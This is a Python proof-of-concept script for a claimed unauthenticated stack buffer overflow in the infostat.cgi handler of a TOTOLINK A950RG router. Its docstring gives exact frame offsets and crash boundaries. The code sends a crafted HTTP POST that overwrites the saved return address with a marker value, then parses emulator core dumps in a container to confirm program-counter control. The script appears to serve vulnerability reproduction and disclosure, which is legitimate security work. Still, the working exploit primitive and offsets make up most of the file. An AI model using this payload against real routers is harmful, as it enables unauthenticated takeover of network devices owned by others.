#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116508 -- TOTOLINK A950RG unauthenticated stack buffer overflow
in /cgi-bin/infostat.cgi (HTTP, lighttpd, no credentials required).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: web_cste/cgi-bin/infostat.cgi (MIPS32 LE, uClibc 0.9.33, non-PIE,
no stack canary).  Reached through the stock lighttpd
(lighttp/lighttpd.conf: cgi.assign = ("" => "") under /cgi-bin/).

The bug
-------
main @0x4034E4:
    v9 = strtol(getenv("CONTENT_LENGTH"), 0, 10) + 1;   /* no bound */
    fread(v11[4096], 1, v9, stdin);                     /* stack overflow */
    sub_402340(v11, v12);

sub_402340 @0x402340:
    strcpy(v9[5120], a1);        /* a1 == main's v11; no bound            */
    ... XOR decode loop ...
    strcpy(a2, v8);              /* a2 == main's v12 (argument slot)      */

Frame arithmetic (verified from the core dumps in evidence/cores-116508/):
  - sub_402340: v9 at fp+0x102c; saved $fp at fp+0x2448; saved $ra at
                fp+0x244c; saved a2 arg slot at fp+0x2454.
                -> 5148 (saved $fp), 5152 (saved $ra), 5160 (saved a2) bytes
                   past the start of v9.
  - main: v11 at fp+0x44, saved $ra at fp+0x204c -> 8200 bytes (not reached
                 for the body lengths used here).

Observed crash boundary through lighttpd (8 trials each, deterministic):
  Body = b'A' * N, Content-Length = N:
    N <= 5143 : NO crash (CGI returns without writing anything -> HTTP 500;
                direct run: rc=0, 0 bytes on stdout/stderr)
    N >= 5144 : CRASH (lighttpd logs "cleaning up CGI: process died with
                signal 11"; qemu-user guest core under /fw/web_cste/cgi-bin/,
                HTTP 200 with Content-Length: 0)
  Body ending with its own NUL (b'A' * k + b'\x00', so strcpy copies exactly
  k bytes):
    k <= 5147 : no crash;  k == 5148 : crash (SIGILL, NUL lands on the saved
    $fp slot);  k == 5152.. : crash;  k == 5156 with the 4-byte marker at
    offset 5152 : clean saved-$ra overwrite -> PC control.

Why 5144 and not the 5156 of the public gist
--------------------------------------------
fread() is called with count = CONTENT_LENGTH + 1, but the client sends only
CONTENT_LENGTH bytes, so the byte at v11[CONTENT_LENGTH] is never written and
keeps stale stack content.  strcpy() then runs on past the body until the
first NUL in that stale data (at v11+5170 in the lighttpd-launched process,
deterministically -> 5170-byte copy for CL 5144).  With CL == 5144 the copy
is 5170 bytes, which reaches the saved $fp (5148), the saved $ra (5152) AND
the saved a2 argument (5160); the corrupted a2 is then used as the
destination of the final strcpy(a2, v8) and the process dies inside uClibc's
strcpy before ever returning.  With CL == 5143 the stale byte at v11[5143]
happens to be NUL, the copy stops at 5143 bytes and nothing is clobbered
(control: A*5143+NUL at CL 5144 does not crash, A*5143+'B' at CL 5144 does).
The gist's "5156 = 5152 + 4-byte word" assumes the body itself is
NUL-terminated at that exact place; with a NUL terminator at offset 5156
(the marker probe below) strcpy stops there, the saved a2 stays intact, and
the overwritten saved $ra is actually USED -> PC control
(pc == ra == 0x42424242, qemu core).

This PoC:
  (1) baseline: POST 100 'A' bytes -> must NOT crash (no new core, no new
      "died with signal" line in lighttpd's log; HTTP 500)
  (2) crash probe: POST 5152 'A' + 0x42424242 (LE) + NUL, Content-Length 5157
      -> new qemu guest core in the container + lighttpd log line
      -> parse the guest core (ELF32 MIPS NT_PRSTATUS) and verify
         signo == 11 and pc == ra == 0x42424242 (PC control)

Usage:
    python3 poc/cve_2026_116508.py --target 127.0.0.1:18098 \
        --container a950rg-116508

  --container is optional.  Without it the PoC can only observe the HTTP
  response (no crash confirmation is possible from the network alone), so the
  verdict is FAIL with an explicit "no crash confirmation" reason.

Exit code 0 only on PASS.  Last line of stdout is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import os
import socket
import struct
import subprocess
import sys
import tempfile
import time

CGI_PATH = "/cgi-bin/infostat.cgi"
CORE_GLOB = "/fw/web_cste/cgi-bin/qemu_infostat.cgi_*.core"
LIGHTTPD_LOG = "/tmp/lighttpd.log"
CRASH_LOG_MARK = "process died with signal 11"

# sub_402340: saved $ra / saved a2 are 5152 / 5160 bytes past the strcpy dest.
RA_OFFSET = 5152
MARKER = 0x42424242
# 5152 filler + 4-byte word 0x42424242 + one NUL terminator -> Content-Length 5157
CRASH_BODY = b"A" * RA_OFFSET + struct.pack("<I", MARKER) + b"\x00"
BASELINE_BODY = b"A" * 100


# --------------------------------------------------------------------------
# network
# --------------------------------------------------------------------------
def parse_target(target, default_port=18098):
    host, port = target, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, path=CGI_PATH, timeout=10.0):
    """Raw-socket HTTP/1.0 POST (never goes through http_proxy)."""
    req = (b"POST " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    status = data.split(b"\r\n", 1)[0].decode("latin1") if data else "<no response>"
    return status, data


# --------------------------------------------------------------------------
# container inspection (docker exec)
# --------------------------------------------------------------------------
def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return r.returncode, r.stdout, r.stderr


def list_cores(container):
    rc, out, _ = dexec(container, "ls -1 %s 2>/dev/null" % CORE_GLOB)
    return set(x.strip() for x in out.decode("latin1").splitlines() if x.strip())


def crash_log_count(container):
    rc, out, _ = dexec(
        container,
        "grep -c '%s' %s 2>/dev/null || true" % (CRASH_LOG_MARK, LIGHTTPD_LOG))
    try:
        return int(out.decode("latin1").strip() or "0")
    except ValueError:
        return 0


def read_core(container, path, timeout=60):
    r = subprocess.run(["docker", "exec", container, "cat", path],
                       capture_output=True, timeout=timeout)
    if r.returncode != 0:
        raise RuntimeError("docker exec cat %s failed: %s"
                           % (path, r.stderr.decode("latin1", "replace")))
    return r.stdout


# --------------------------------------------------------------------------
# qemu-user MIPS guest core parsing (ELF32 LE, NT_PRSTATUS)
# --------------------------------------------------------------------------
def parse_core(blob):
    """Return dict(signo, pc, ra, sp, gpr) from the first NT_PRSTATUS note.

    Layout of the 256-byte NT_PRSTATUS description written by qemu-user for
    MIPS32 (verified against the two cores kept in evidence/cores-116508/ and
    consistent with the separate `cste_sub` cores of CVE-2026-150795):
      word 0      si_signo
      words 24..55  the 32 GPRs r0..r31 (r31 = ra at word 55, r29 = sp at 53)
      word 58     pc
    """
    if blob[:4] != b"\x7fELF":
        raise ValueError("not an ELF core")
    ei_class = blob[4]
    if ei_class != 1:
        raise ValueError("not an ELF32 core (EI_CLASS=%d)" % ei_class)
    e_phoff = struct.unpack_from("<I", blob, 28)[0]
    e_phentsize = struct.unpack_from("<H", blob, 42)[0]
    e_phnum = struct.unpack_from("<H", blob, 44)[0]
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = \
            struct.unpack_from("<IIIIIIII", blob, o)
        if p_type != 4:  # PT_NOTE
            continue
        off, end = p_offset, p_offset + p_filesz
        while off < end:
            namesz, descsz, ntype = struct.unpack_from("<III", blob, off)
            off += 12
            off += (namesz + 3) & ~3
            desc = blob[off:off + descsz]
            off += (descsz + 3) & ~3
            if ntype == 1 and descsz >= 64 * 4:  # NT_PRSTATUS
                w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
                gpr = list(w[24:24 + 32])
                return {"signo": w[0], "pc": w[58], "ra": gpr[31],
                        "sp": gpr[29], "gpr": gpr}
    raise ValueError("no NT_PRSTATUS note found in core")


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-116508 TOTOLINK A950RG infostat.cgi overflow PoC")
    ap.add_argument("--target", default="127.0.0.1:18098",
                    help="host:port of the lighttpd exposing /cgi-bin/infostat.cgi")
    ap.add_argument("--container", default=None,
                    help="docker container name for core/log inspection "
                         "(required for a PASS verdict)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="socket timeout for each HTTP request")
    ap.add_argument("--core-max-wait", type=float, default=6.0,
                    help="how long to poll the container for the crash core")
    args = ap.parse_args()

    host, port = parse_target(args.target)
    ev = []
    ok = False

    can_inspect = False
    if args.container:
        rc, _, _ = dexec(args.container, "true")
        can_inspect = (rc == 0)
        if not can_inspect:
            print("[!] cannot docker exec into %s -- falling back to HTTP-only "
                  "observation (no PASS possible)" % args.container)

    print("[1] baseline: POST %d bytes of 'A' to http://%s:%d%s"
          % (len(BASELINE_BODY), host, port, CGI_PATH))
    baseline_ok = False
    try:
        cores_before = list_cores(args.container) if can_inspect else set()
        log_before = crash_log_count(args.container) if can_inspect else 0
        st_b, body_b = http_post(host, port, BASELINE_BODY, timeout=args.timeout)
        time.sleep(0.4)
        cores_after_b = list_cores(args.container) if can_inspect else set()
        log_after_b = crash_log_count(args.container) if can_inspect else 0
        new_cores_b = cores_after_b - cores_before
        print("    HTTP: %s  (%d response bytes)" % (st_b, len(body_b)))
        if can_inspect:
            print("    new core: %s | lighttpd crash-log delta: %d"
                  % (sorted(new_cores_b) or "none", log_after_b - log_before))
            baseline_ok = (not new_cores_b) and (log_after_b == log_before)
            ev.append("baseline_%dB=%s" % (len(BASELINE_BODY),
                                           "no-crash" if baseline_ok else "CRASHED"))
        else:
            baseline_ok = True   # cannot tell; only non-fatal for the verdict
    except OSError as e:
        print("    request failed: %s" % e)
        print("REPRO_VERDICT: FAIL infostat.cgi not reachable at %s:%d (%s)"
              % (host, port, e))
        return 1

    print("[2] crash probe: POST %d bytes = 5152*'A' + %s + NUL, "
          "Content-Length=%d" % (len(CRASH_BODY), struct.pack("<I", MARKER).hex(),
                                 len(CRASH_BODY)))
    cores_before = list_cores(args.container) if can_inspect else set()
    log_before = crash_log_count(args.container) if can_inspect else 0
    try:
        st_c, body_c = http_post(host, port, CRASH_BODY, timeout=args.timeout)
    except OSError as e:
        print("    request failed: %s" % e)
        print("REPRO_VERDICT: FAIL crash request connection error (%s)" % e)
        return 1
    print("    HTTP: %s  (%d response bytes)" % (st_c, len(body_c)))
    ev.append("http=%s" % st_c)

    regs = None
    new_core = None
    if can_inspect:
        # wait for a guest core (strong evidence); the lighttpd log line may
        # be written at the same time or a little later (mod_cgi logs
        # "cgi died, pid:" first on some paths), so do not block on it.
        deadline = time.time() + args.core_max_wait
        while time.time() < deadline:
            new_cores = list_cores(args.container) - cores_before
            if new_cores:
                new_core = sorted(new_cores)[-1]
                break
            time.sleep(0.05)
        if new_core is None:
            new_cores = list_cores(args.container) - cores_before
            if new_cores:
                new_core = sorted(new_cores)[-1]
        # give the log line a short grace period once the core is there
        log_after = crash_log_count(args.container)
        if new_core and log_after <= log_before:
            log_deadline = time.time() + 2.0
            while time.time() < log_deadline:
                log_after = crash_log_count(args.container)
                if log_after > log_before:
                    break
                time.sleep(0.05)
        crash_log_seen = log_after > log_before
        ev.append("log_signal11=%s" % ("yes" if crash_log_seen else "no"))
        print("    lighttpd crash-log delta: %d (%s)"
              % (log_after - log_before, CRASH_LOG_MARK))

        if new_core:
            ev.append("core=%s" % os.path.basename(new_core))
            print("[3] guest core: %s" % new_core)
            try:
                blob = read_core(args.container, new_core)
                regs = parse_core(blob)
            except Exception as e:  # noqa: BLE001 - report and fail cleanly
                print("    could not parse core: %s" % e)
                regs = None
            if regs:
                print("    signo=%d  pc=0x%08x  ra=0x%08x  sp=0x%08x"
                      % (regs["signo"], regs["pc"], regs["ra"], regs["sp"]))
                ev.append("signo=%d" % regs["signo"])
                ev.append("pc=0x%08x" % regs["pc"])
                ev.append("ra=0x%08x" % regs["ra"])
                # PASS gate = crash + PC control proven by the guest core
                # (signo 11, pc == ra == marker).  The lighttpd crash-log line
                # is recorded as corroboration but is NOT required: mod_cgi
                # may log "cgi died, pid:" first and emit the
                # "process died with signal 11" line slightly later.
                ok = (baseline_ok
                      and regs["signo"] == 11
                      and regs["ra"] == MARKER and regs["pc"] == MARKER)
            else:
                ok = False
        else:
            ok = False
            ev.append("no new core in %s" % os.path.dirname(CORE_GLOB))
            print("    no new qemu guest core appeared")
    else:
        # Network-only mode: no crash confirmation is possible.
        ev.append("no-container: crash not confirmed")
        print("[3] no --container given: core/log inspection skipped")
        ok = False

    if ok:
        print("REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/infostat.cgi "
              "(Content-Length=%d, saved $ra of sub_402340 taken over) crashed "
              "the CGI with SIGSEGV inside qemu-user and yielded PC control "
              "(pc==ra==0x42424242); baseline 100 B did not crash (%s)"
              % (len(CRASH_BODY), "; ".join(ev)))
    else:
        print("REPRO_VERDICT: FAIL crash/PC-control not confirmed (%s)"
              % "; ".join(ev))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
